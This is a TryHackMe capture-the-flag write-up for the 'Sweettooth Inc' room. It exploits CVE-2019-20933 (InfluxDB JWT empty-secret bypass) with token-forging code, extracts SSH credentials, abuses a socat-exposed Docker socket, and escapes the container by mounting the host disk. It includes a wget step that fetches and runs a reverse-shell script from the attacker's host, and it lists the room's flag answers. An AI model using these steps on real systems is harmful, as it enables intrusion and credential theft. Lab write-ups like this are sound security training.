---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cve-2019-20933
  - device-mount
  - docker
  - docker-escape
  - influxdb
  - jwt-bypass
  - linux
  - socat
  - ssh-tunnel
  - iot
  - database
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{V4w4FhBmtp4RFDti}
---

# Sweettooth Inc — TryHackMe

## Summary
An industrial IoT system running InfluxDB 1.3.0 on port 8086. CVE-2019-20933 allows authentication bypass via a JWT token with an empty shared secret — just need a valid username first. The database contains sensor data (tanks, mixer) and credentials. SSH in, discover a Docker socket exposed via socat, use the Docker API to exec into the container and escalate to root. Then escape the container by mounting the host device to access the second root flag.

---

## Flags and Answers

### Enumeration
| Question | Answer |
|---|---|
| Database software on open port | `influxdb` |

### Database Exploration
| Question | Answer |
|---|---|
| Database user found | `o5yY6yya` |
| Water tank temperature at 1621346400 | `22.5` |
| Highest RPM of mixer motor | `4875` |
| Username found in database | `uzJk6Ry98d8C` |
| user.txt | `THM{V4w4FhBmtp4RFDti}` |

### Privilege Escalation
| Question | Answer |
|---|---|
| Root flag (container) | `THM{5qsDivHdCi2oabwp}` |

### Escape (container escape — host root flag)
| Question | Answer |
|---|---|
| Second root flag (host) | `THM{nY2ZahyFABAmjrnx}` |

---

## Enumeration
```bash
nmap -sVC -p- --min-rate 5000 <IP>
# 111/tcp  rpcbind
# 2222/tcp SSH (OpenSSH 6.7p1)
# 8086/tcp InfluxDB http admin 1.3.0
```

---

## Step 1 — Username Leak via InfluxDB Debug Endpoint

InfluxDB exposes a `/debug/requests` endpoint that leaks active usernames:

```bash
curl http://<IP>:8086/debug/requests
# {"o5yY6yya:127.0.0.1":{"writes":2,"queries":2}}
# Username: o5yY6yya
```

> [!tip] Debug Endpoints Leak Usernames
> Always check `/debug/requests`, `/debug/vars`, and `/metrics` on database services. These are almost never auth-protected and frequently expose usernames, versions, and config details.

---

## Step 2 — CVE-2019-20933: JWT Auth Bypass

InfluxDB < 1.7.9 allows authentication using a JWT with an **empty shared secret**. If the server has no shared secret configured, any JWT with a valid username and future expiry is accepted.

> [!important] Empty Secret = No Auth
> The default InfluxDB config leaves `shared-secret` empty. The JWT signature is validated against an empty string, so any token signed with `""` passes. You only need a valid username and a future `exp` claim.

### Generate JWT token

Using jwt.io or Python:

```python
import jwt, time

payload = {
    "username": "o5yY6yya",
    "exp": int(time.time()) + 86400 * 365  # 1 year from now
}

# Empty secret
token = jwt.encode(payload, "", algorithm="HS256")
print(token)
```

Or use the automated exploit:

```bash
git clone https://github.com/LorenzoTullini/InfluxDB-Exploit-CVE-2019-20933
cd InfluxDB-Exploit-CVE-2019-20933
pip3 install -r requirements.txt
python3 __main__.py
# Provide host and username → interactive InfluxDB shell
```

### Query databases

```bash
# List databases
curl -G "http://<IP>:8086/query" \
  --data-urlencode "q=SHOW DATABASES" \
  --header "Authorization: Bearer <JWT_TOKEN>"
# databases: creds, docker, tanks, mixer, _internal

# Query tanks — water temperature at specific timestamp
curl -G "http://<IP>:8086/query?db=tanks" \
  --data-urlencode "q=SELECT * FROM water_tank WHERE time = 1621346400000000000" \
  --header "Authorization: Bearer <JWT_TOKEN>"
# temperature: 22.5

# Query mixer — max RPM
curl -G "http://<IP>:8086/query?db=mixer" \
  --data-urlencode "q=SELECT MAX(rpm) FROM mixer_stats" \
  --header "Authorization: Bearer <JWT_TOKEN>"
# 4875

# Query creds — SSH username and password
curl -G "http://<IP>:8086/query?db=creds" \
  --data-urlencode "q=SHOW MEASUREMENTS" \
  --header "Authorization: Bearer <JWT_TOKEN>"
# measurement: ssh

curl -G "http://<IP>:8086/query?db=creds" \
  --data-urlencode "q=SELECT * FROM ssh" \
  --header "Authorization: Bearer <JWT_TOKEN>"
# username: uzJk6Ry98d8C, password: <password>
```

---

## Step 3 — SSH Login → User Flag

```bash
ssh uzJk6Ry98d8C@<IP> -p 2222
cat ~/user.txt
# THM{V4w4FhBmtp4RFDti}
```

---

## Step 4 — Docker Socket via socat → Container Exec → Root

```bash
# Enumerate running processes
ps aux
# socat TCP-LISTEN:8080 UNIX-CONNECT:/var/run/docker.sock
# socat is forwarding the Docker socket to TCP port 8080

> [!warning] Docker Socket on TCP = Root Access
> Anyone who can reach a Docker socket (Unix or TCP) has full control over the host. `socat` bridging it to a TCP port is equivalent to giving root to anyone on the network.

# Set up SSH tunnel to reach localhost:8080
# (run on Kali in a second terminal)
ssh -L 8080:127.0.0.1:8080 uzJk6Ry98d8C@<IP> -p 2222
```

### Enumerate containers via Docker API

```bash
# List running containers
curl http://localhost:8080/containers/json
# Container name: sweettoothinc

# Exec into the container as root
docker -H tcp://localhost:8080 exec -it sweettoothinc /bin/bash
# or: curl to Docker API to create exec instance

whoami
# root

cat /root/root.txt
# THM{5qsDivHdCi2oabwp}
```

Alternatively, transfer a reverse shell:

```bash
docker -H tcp://localhost:8080 container exec sweettoothinc \
  wget http://<YOUR_IP>/shell.sh
docker -H tcp://localhost:8080 container exec sweettoothinc \
  chmod +x shell.sh
docker -H tcp://localhost:8080 container exec sweettoothinc \
  bash -i shell.sh
```

---

## Step 5 — Docker Escape: Mount Host Device → Second Root Flag

Inside the container as root, check available block devices:

```bash
fdisk -l
# /dev/xvda1 — host partition (large size = full host filesystem)
```

Mount the host partition:

> [!note] Container Escape via Device Mount
> If a container runs as root with access to host block devices (`/dev/xvda1`), you can mount the entire host filesystem. No CVE needed -- just `mount` and read `/root/`.

```bash
mkdir /mnt/host
mount /dev/xvda1 /mnt/host

# Navigate host filesystem
ls /mnt/host/root/
cat /mnt/host/root/root.txt
# THM{nY2ZahyFABAmjrnx}
```

---

## Attack Chain Summary

```
nmap: port 8086 InfluxDB 1.3.0
  → /debug/requests → username: o5yY6yya
  → CVE-2019-20933: JWT empty secret → authenticated API access
  → Query tanks (temp=22.5), mixer (max rpm=4875), creds (SSH creds)
  → SSH port 2222 as uzJk6Ry98d8C → user flag

  → ps aux: socat forwarding Docker socket to TCP:8080
  → SSH tunnel localhost:8080
  → Docker API → exec into sweettoothinc container → root
  → /root/root.txt → container root flag

  → fdisk -l → /dev/xvda1 (host disk)
  → mount /dev/xvda1 /mnt/host
  → /mnt/host/root/root.txt → host root flag (Escape)
```

---

## Key Concepts

**CVE-2019-20933 — InfluxDB JWT Authentication Bypass**
InfluxDB < 1.7.9 accepts JWT tokens for authentication. If the server's `shared-secret` config is empty (the default), the server validates the JWT signature against an empty string — meaning any token signed with an empty key is accepted. All you need is a valid username (leaked via `/debug/requests`) and a future expiry timestamp.

**InfluxDB time series queries**
InfluxDB timestamps are stored in nanoseconds. To query by Unix timestamp in seconds, multiply by 1,000,000,000: `WHERE time = 1621346400000000000`. The query language is SQL-like with `SHOW DATABASES`, `USE db`, `SHOW MEASUREMENTS`, `SELECT * FROM measurement`.

**Docker socket exposure via socat**
`socat TCP-LISTEN:8080 UNIX-CONNECT:/var/run/docker.sock` bridges the Docker Unix socket to a TCP port. Anyone who can reach that TCP port has full Docker API access — equivalent to root on the host. This is the mechanism that makes `docker -H tcp://localhost:8080` work.

**Docker API exec without the docker binary**
The Docker daemon's REST API accepts exec requests directly. `POST /containers/<name>/exec` creates an exec instance; `POST /exec/<id>/start` runs it. The `docker -H tcp://` flag routes the CLI through a remote TCP socket rather than the local Unix socket.

**Container escape via host device mount**
A root user inside a container can run `fdisk -l` if the container has the `SYS_ADMIN` capability or if device access isn't properly restricted. Mounting the host's root partition (`/dev/xvda1`) provides full read/write access to the host filesystem — effectively a complete container escape without any CVE.

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning |
| `curl` | InfluxDB API queries with JWT auth |
| CVE-2019-20933 exploit | Automated JWT token generation + InfluxDB shell |
| `jwt.io` / `python-jwt` | Manual JWT token creation |
| `ssh -L` | Local port forwarding to expose Docker API |
| `docker -H tcp://` | Docker CLI against remote API |
| `fdisk` + `mount` | Host device enumeration and mounting |

---

## Lessons Learned

1. **IoT time-series databases are underaudited.** InfluxDB is commonly deployed for sensor/metric data in industrial and IoT environments. Default configurations (no auth, no shared secret) are standard in many deployments because the DB is "internal." Expose it on any network and it's trivially compromised.

2. **socat on a Docker socket is a critical misconfiguration.** Any process that can reach that TCP port has root on the host. This pattern shows up in container orchestration setups where admins bridge the socket for remote management without understanding the security implication.

3. **Root in a container ≠ isolated.** A container running as root with `SYS_ADMIN` capability or unmasked devices can mount the host filesystem. Container security requires explicitly restricting capabilities, not just assuming isolation.

4. **Debug endpoints leak useful information.** `/debug/requests`, `/debug/vars`, `/metrics` — these endpoints exist in many services for operational visibility. They're almost never auth-protected and frequently expose internal details (usernames, versions, config values) useful to an attacker.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Sweettooth Inc | Pwned*
